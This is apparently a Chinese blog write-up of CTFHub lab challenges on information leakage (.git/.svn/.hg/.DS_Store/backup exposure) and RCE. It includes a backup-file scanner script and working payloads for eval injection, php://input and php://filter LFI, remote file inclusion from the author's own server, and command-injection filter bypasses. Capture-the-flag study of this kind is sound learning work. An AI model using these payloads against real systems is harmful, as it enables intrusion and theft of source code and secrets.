---
title: CTFHub 信息泄露与 RCE 技能树
categories:
  - 2026极客
  - Web
tags:
  - CTFHub
  - 信息泄露
  - RCE
  - 靶场
description: web 靶场
abbrlink: 2d5afe93
date: 2027-01-01 23:30:00
---

<!-- more -->

## 1. 环境与准备

- Kali Linux 虚拟机在三面已经安装并用过，基础命令和几种工具的使用也已学过
- 遍历网页抓目录、备份文件要写脚本批量跑；当时只能看懂脚本每一行在做什么，还写不出整段，于是让 AI 生成了一个 `scan.py`
- 思路：把常见文件名和备份后缀两两组合，用 `HEAD` 请求看状态码，多线程并发

```python
import urllib.request      # 标准库，和 request 功能差不多，request 更强大
import urllib.error        # 异常处理
import concurrent.futures  # 并发执行模块，支持多线程

target = "http://目标地址/"  # 填要扫的站点

names = ["web", "website", "backup", "back", "www", "wwwroot", "temp",
         "site", "src", "source", "index", "dump", "data", "test", "1", "favicon"]
exts = ["tar", "tar.gz", "zip", "rar", "tar.bz2", "7z", "gz", "bak"]

# 排列组合生成所有可能的文件名
candidates = [n + "." + e for n in names for e in exts]

def probe(name):
    url = target + name
    # 用 HEAD 方法请求，只看文件是否存在
    try:
        request = urllib.request.Request(url, method="HEAD", headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(request, timeout=10) as r:
            # 返回文件名、状态码、文件大小、文件类型；字段缺失时用 ? 占位避免报错
            return name, r.status, r.headers.get("Content-Length", "?"), r.headers.get("Content-Type", "?")
    except urllib.error.HTTPError as e:
        return name, e.code, e.headers.get("Content-Length", "?"), e.headers.get("Content-Type", "?")
    except Exception as e:
        # 其他异常只取错误信息前 40 个字符
        return name, "ERR", str(e)[:40], "-"

with concurrent.futures.ThreadPoolExecutor(max_workers=32) as ex:
    result = list(ex.map(probe, candidates))

for name, status, length, ctype in result:
    if status == 200:
        print(f"[HIT] {name}  status={status} len={length} type={ctype}")
    elif status not in (404,):
        print(f"[??]  {name}  status={status} len={length} type={ctype}")

print("scan done:", len(candidates), "candidates")
```

## 2. 信息泄露

- 启动 CTFHub 信息泄露技能树，按题目类型分为目录遍历、PHPINFO、备份文件下载、Git 泄露、SVN 泄露、HG 泄露

![信息泄露技能树](02-info-leak-list.png)

### 目录遍历

- 目录遍历就是之前学过的目录穿越，从 Web 目录逐级用 `../` 往上退
- 这题没有直接给出 flag 文件名，只是一个 4×4 的目录组合，共 16 种路径要逐个尝试
- Linux 文件名不依赖后缀，flag 文件可以直接叫 `flag`，也可以叫 `flag.txt`；Windows 下大概率叫 `flag.txt`
- 遍历到 `/flag_in_here/3/2/flag.txt`，拿到 flag：`ctfhub{96aad3d239829d576cd135fd}`

![目录遍历拿到 flag](03-directory-traversal.png)

### PHPINFO

- phpinfo 页面是服务运行时的配置信息，三面已经学过
- 直接 `Ctrl+F` 搜索 `flag`，环境变量里就是：`ctfhub{0e45e99adff77809b4717549}`

![phpinfo 搜索 flag](04-phpinfo-flag.png)

### 网站源码备份

- 网站源码备份文件常见压缩格式有 `tar`、`tar.gz`、`zip`、`rar`、`tar.bz2`、`7z`、`gz`，备份文件还有 `bak`
- 用脚本按常见备份文件名跑一遍，命中 `www.zip`，下载解压后看到 `50x.html`、`index.html`、`flag_3031926938.txt`
- 一开始以为每个文件下面都藏了一份 flag；实际解压只是拿到 flag 文件名，把文件名拼到 URL 上访问才能拿到 flag
- 访问 `/flag_3031926938.txt` 即可

![网站源码备份 www.zip](05-backup-source.png)

### bak 文件

- 服务器通常只把 `.php`、`.php5` 等后缀交给 PHP 引擎执行；`.bak`、`.php_bak` 这类后缀不在处理清单里，会被当作普通静态文本直接返回给浏览器
- 访问 `index.php.bak` 拿到源码，注释里就是 flag：`ctfhub{6803baafd1d0c2ed2d71b9d9}`

![index.php.bak 中的 flag](06-bak-flag.png)

### vim 缓存

- **产生原因**：vim 编辑文件时会创建隐藏的临时交换文件，实时备份修改缓冲区的内容
  - **正常退出**：把交换文件内容合并回原文件，并自动删除临时文件
  - **异常退出**：直接关闭终端、SSH 连接断开、断电或 vim 进程崩溃，带源码内容的交换文件会留在服务器上
- `.swp` 后缀不在服务器解析范围内，会被当作普通文本返回；通过目录扫描发现并下载，再用 `vim -r .index.php.swp` 恢复出网站源码
- 同一个文件多次异常退出时，vim 不覆盖旧交换文件，而是按字母倒序依次生成 `.swo`、`.swn`、`.swm`、`.swl`
- 交换文件是隐藏文件，找它时文件名前面要带 `.`
- 恢复后查看 `index.php`，注释里带 flag（截图所示）

![vim -r 恢复 .swp](07-vim-swp-restore.png)

### .DS_Store

- `.DS_Store` 是 macOS 保存文件夹视图设置、图标位置、排序方式等元数据的文件，同时记录该目录下的文件名清单，类似 Windows 的 `desktop.ini`
- 在斜杠后面直接加 `.DS_Store` 访问并下载，解析内容取得 flag 文件名 `865f69972f70736aa618adcdee56daba.txt`
- 再访问该文件，拿到 `ctfhub{153f539241cf769639a7853d}`

![.DS_Store 得到 flag 文件名](08-ds-store-flag.png)

### Git 泄露

- 网站服务器不小心把 `.git` 目录暴露出来，就可以下载里面的文件，还原源码、提交历史、密码、密钥等敏感内容
- `.git` 是 Git 版本库的核心文件夹，存放整个仓库的版本数据，用来记住文件的历史版本、随时翻回去
- 成因：大量开发人员用 Git 做版本控制并对站点自动部署，配置不当时可能把 `.git` 文件夹直接部署到线上环境
- 利用脚本 GitHack：目标暴露 `.git` 目录时会自动下载重要文件并还原解析；本地是 Python 3，安装了更适配的 `githacker`
- Git 中存放数据的三个位置和读取方式：

| 阶段 | 中文 | 数据存哪 | 怎么读 |
| --- | --- | --- | --- |
| 工作区 | working tree | 就是看到的普通文件 | `cat 文件名` |
| 暂存区 | index | `.git/index` + 一个 blob 对象 | `git show :文件名` |
| 仓库 | commit 历史 | 一串快照，用 hash 索引 | `git show <hash>` |

- Git 里还有几个容易藏东西的地方：
  - **stash**：`git stash` 把工作区和暂存区的改动临时封存成一个特殊提交（有 `refs/stash` 标签），它不在 `git log` 的正常分支线上，要用 `git stash show -p` 单独读
  - **悬空对象**：`git reset --hard` 或删除分支后，原来的 commit/blob 还在 `.git/objects` 里，只是没人引用，`git log` 看不到，得用 `git fsck --lost-found` 把没主的对象捞出来
- 排查流程：

```bash
git log --oneline        # ① 有可疑提交? → git show <hash>
git stash list           # ② 有 stash? → git stash show -p
git status               # ③ 有 staged 文件? → git show :文件名
git fsck --lost-found    # ④ 都没有? → 捞悬空对象，git show <hash>
```

![Git 泄露点与获取方式](10-git-leak-flow.png)

### Git 泄露：Log

- 用 githacker 扫描目标，把 `.git` 还原成本地仓库

![githacker 还原仓库](11-git-log-githacker.png)

- 读提交历史，找到 `add flag` 那一笔提交

![git log 找到 add flag](12-git-log-flag.png)

- 提交里 flag 文件为 `15631922612912.txt`，内容是 `ctfhub{70eca26e279b3b6530db51a5}`，提交历史里还能看到后一次把 flag 删除的提交

### Git 泄露：Stash

- `git log` 没有结果，换个地方翻：`git stash list` 找到 stash 记录，`git show refs/stash` 查看内容
- flag 在文件 `17407150482299.txt` 中：`ctfhub{b9bc9e96ad100e7c5dc9203f}`

![git stash 中的 flag](13-git-stash-flag.png)

### Git 泄露：Index

- 这题没有用到暂存区：`git log` 里直接有 `add flag` 的提交，看提交内容就已经拿到 flag

### SVN 泄露

- SVN 与 Git 类似，也是版本控制工具；网站没有清理版本控制残留文件夹 `.svn` 就会泄露
- `.svn` 里几个关键文件：
  - `entries`：记录这个目录管理了哪些文件
  - `wc.db`（SVN 1.7+）：SQLite 数据库，存文件路径、版本、原始内容
  - `pristine` 目录：存放各个文件的原始备份
- 下载 `.svn/wc.db`，先查 `NODES` 表找文件内容清单：

```bash
sqlite3 wc.db "SELECT local_relpath, presence FROM NODES;"
```

- 结果里 `index.html|normal`，而 `flag_113837382.txt|not-present` 说明 flag 文件不在工作目录

![wc.db 中的 NODES 记录](15-svn-nodes-sqlite.png)

- 查 `PRISTINE` 表取得内容存放的编号：

```bash
sqlite3 wc.db "SELECT checksum, size FROM PRISTINE;"
```

- `checksum` 是文件内容的 SHA-1 指纹，SVN 拿它当“货仓格子编号”
- 按规则拼路径下载 `.svn/pristine/<hash前两位>/<完整hash>.svn-base`，本题为 `.svn/pristine/06/06a88148058a0a6a52ca8a4632b342732d688523.svn-base`
- 打开内容得到 `ctfhub{389c29aef19a35f9fe2a8d3c}`

![pristine 中的 flag](16-svn-pristine-flag.png)

### HG 泄露

- Mercurial（hg）也是版本控制工具，和 Git 类似；站点未清理 `.hg` 目录造成源码泄露
- `.hg` 里几个核心位置：
  - `.hg/store/` 存放所有变更集、文件快照和历史改动
  - `store/data/` 按目录存放文件原始内容，保存各个版本
  - `store/00changelog.i` 变更日志，记录每次提交、作者、时间、改动文件列表，相当于 `hg log` 的底层数据库
  - `store/00manifest.i` 清单文件，记录每个版本对应的所有文件和哈希
  - `.hg/dirstate` 工作区状态文件；`.hg/branch` 当前分支名；`.hg/requires` 标记仓库使用的功能版本
- 对 hg 不熟，下载 hg 客户端用于重建仓库
- 把元数据按路径全部拉下来，包括 `.hg/requires`、`.hg/store/00changelog.i`、`.hg/store/00manifest.i`、`.hg/store/fncache`

![拉取 .hg 元数据](18-hg-download-metadata.png)

- 读历史提交记录，找到 `add flag` 那次：`changeset 1:e36b27b63f5d`，`changeset 0:605db64538f3` 是 init

![hg log 查看提交](19-hg-log.png)

- `hg manifest 1:e36b27b63f5d` 找到 flag 文件名 `flag_2400128439.txt`
- 直接下载失败返回 404，文件名对不上：**dotencode 中文件名以 `_` 结尾的会被写成 `__`**，这是 hg 的特性；用 `store.encodefilename` 把逻辑名转换为磁盘上真实存储的名字，改后成功下载

![hg 下载与文件名编码](20-hg-download.png)

- 用 `hg cat -r 1 flag_2400128439.txt` 读取历史版本内容，拿到 `ctfhub{d98ef14dff9eef9a85554f47}`

![hg cat 读取历史版本 flag](21-hg-cat-flag.png)

## 3. RCE

### eval 执行

- 入口参数 `cmd` 的值会被 `eval` 当作 PHP 代码执行
- 先目录穿越看 flag 文件在哪：`cmd=system("ls ../../../");` 退到根目录，看到有 flag 文件

![eval 执行目录穿越列根目录](22-eval-ls-root.png)

- 在文件名前加 `/` 表示从根目录读：`cmd=system("cat /flag_23226");`
- 拿到 `ctfhub{a010c535087ab3975cbbc2e6}`

![eval 执行读取 flag](23-eval-cat-flag.png)

### 文件包含

- 题目给了一个 `shell.txt`，页面提示 `i have a shell, how to use it ?`
- `.txt` 后缀导致它无法直接当 PHP 代码运行，需要文件包含去包含它
- URL 用 `?file=shell.txt`，POST body 用 `ctfhub=system("cat /flag");`
- 返回 `ctfhub{acdb3c2e2b0a3f5ea745c537}`

![文件包含执行 shell.txt](24-include-shell-flag.png)

### LFI

- **php://input**：PHP 伪协议 `php://input` 会读取 POST 请求体内容，并当作 PHP 代码执行
  - 用 HackBar 请求 `?file=php://input`，body 写 `<?php system('ls');?>`
  - HackBar 转发的 POST body 有问题，疑似经过了编码；抓包发包也返回 400，未找到原因
  - 最后改用浏览器控制台发 `fetch` 才成功

![HackBar 请求 php://input](25-php-input-hackbar.png)

```javascript
fetch(location.origin + '/?file=php://input', {
  method: 'POST',
  body: '<?php echo file_get_contents("/flag_17591"); ?>'
}).then(r => r.text()).then(console.log)
```

- 控制台回显 `ctfhub{0659d685a6439183ddad512f}`

![控制台 fetch 得到 flag](26-php-input-console-flag.png)

- **读取源码**：用 `php://filter` 过滤器读文件，payload 为 `?file=php://filter/read=convert.base64-encode/resource=/flag`
- 页面回显 base64，丢到 Burp 解码器解出 `ctfhub{e4932f27957859c217698fa4}`

![php://filter 读源码并解码](27-lfi-filter-decode.png)

### RFI

- `allow_url_include` 和 `allow_url_fopen` 均开启时，可以加载一个 URL 上的内容，并当作 PHP 代码执行
- 在自己的公网 VPS 上建 `/tmp/rfi/shell.txt`，内容为：

```php
<?php echo file_get_contents("/flag"); ?>
```

- 在 `/tmp/rfi` 目录执行 `python3 -m http.server 8000` 起 HTTP 服务

![VPS 搭建 HTTP 服务](29-rfi-http-server.png)

- 浏览器访问 `http://218.244.144.85:8000/shell.txt`，确认能读到内容

![远程 shell.txt 内容](28-rfi-shell-source.png)

- HackBar 请求 `?file=http://218.244.144.85:8000/shell.txt`，拿到 `ctfhub{5758622aa4647ce7b4f6ee7f}`

![RFI 包含远程文件拿到 flag](30-rfi-flag.png)

### 命令注入

- 页面输入 IP 后执行 Ping，输入会拼进命令执行；参数通过 GET 的 `ip` 传递
- 回显按数组逐行输出；如果 flag 文件内容带 `<?`，HTML 会把 `<?` 当作注释符号，页面看起来是空白，要查看页面源代码才能看到 flag

### 无过滤

- 用管道符拼接命令：`127.0.0.1|ls` 发现 `2204145336613.php`、`index.php`
- 再 `127.0.0.1|pwd` 打印当前工作目录，把目录拼进 URL 访问该文件，拿到 flag

![命令注入无过滤列目录](31-cmd-ls.png)

- 直接输入正确 payload 后，回显里的 `<?` 被 HTML 当注释，flag 被注释掉；查看页面源代码即可看到 flag

![页面回显被 HTML 注释](32-cmd-html-comment.png)

### 过滤 cat

- 换命令读文件：
  - `tac`：反向输出
  - `nl`：带行号打印
  - `head` + `tail`：读前后再拼接
  - `more` + `less`
  - `grep .`：`.` 匹配任意字符，输出全部内容
- cat 变形：`c"a"t`、`c'a't`、`ca\t` 等，shell 会把引号和转义去掉，仍按 cat 执行

### 过滤空格

- `{a,b}` 花括号展开相当于 `a b`，这关行不通
- `${IFS}` 或 `$IFS$9`：内部字段分隔符，默认包含空格，用来替代空格
- Tab 键在 URL 中编码为 `%09`，也能当空格用

![过滤空格查看源码拿 flag](33-cmd-space-flag.png)

- flag 被注释在 `<?php // ctfhub{668e2190b89541efe1ada22f}` 里，查看页面源代码得到 `ctfhub{668e2190b89541efe1ada22f}`

### 过滤目录分隔符

- 分步进行：先 `cd` 进目录，再 `cat` 读文件
- 用 `$(printf "\57")` 命令替换拼接，八进制 `\57` 输出 `/`
- 用环境变量截取 `${PATH:0:1}` 取 `PATH` 第一位 `/`，和 SSTI 里字符构造思路相似
- 少用管道符 `|`，多用 `&&`：管道符前一条没有输出就会断掉，`&&` 在前一条成功后再执行下一条
- 先 `ls` 找到目标文件名（图），再进目录读取；查看页面源代码得到 `ctfhub{79c459b8e0e0a05318af40a3}`

![过滤目录分隔符 ls](34-cmd-slash-ls.png)

![过滤目录分隔符查看源码拿 flag](35-cmd-slash-flag.png)

### 过滤运算符

- 运算符被过滤，但分号 `;` 没有过滤
- `\n` 换行符 URL 编码为 `%0a`，可以充当命令分隔符
- 查看页面源代码得到 `ctfhub{aab2f12c0f6d4948491df5cb}`

![过滤运算符查看源码拿 flag](36-cmd-operator-flag.png)

### 综合过滤

- 结合前面几关：换行符 `%0a` 分隔命令、`%09` 代替空格、通配符绕过关键字
- 先在 URL 里用换行符编码 `ls`，列出 `flag_286292701823560.php`

![综合过滤 ls 结果](37-cmd-comprehensive-ls.png)

- `*` 是通配符，匹配符合前面要求的所有字符串，拦截 `flag` 时可用 `fla*` 绕过
- `?` 匹配任意单个字符，例如 `fl?g` 可以匹配 `flag`
- 用 `127.0.0.1%0acd%09fl?g_is_here%0a` 的形式进入目录并读取文件；flag 同样在 `<?php //` 后被注释，查看页面源代码拿到 `ctfhub{5f767b625b1bae56830a435b}`

![综合过滤查看源码拿 flag](38-cmd-comprehensive-flag.png)

## 4. 附记

- Python / Jinja2 模板中，点号后面只能跟属性名，不能跟带引号的字符串做拼接，取属性要用 `[]` 下标（例如 `lipsum["__globals__"]`）
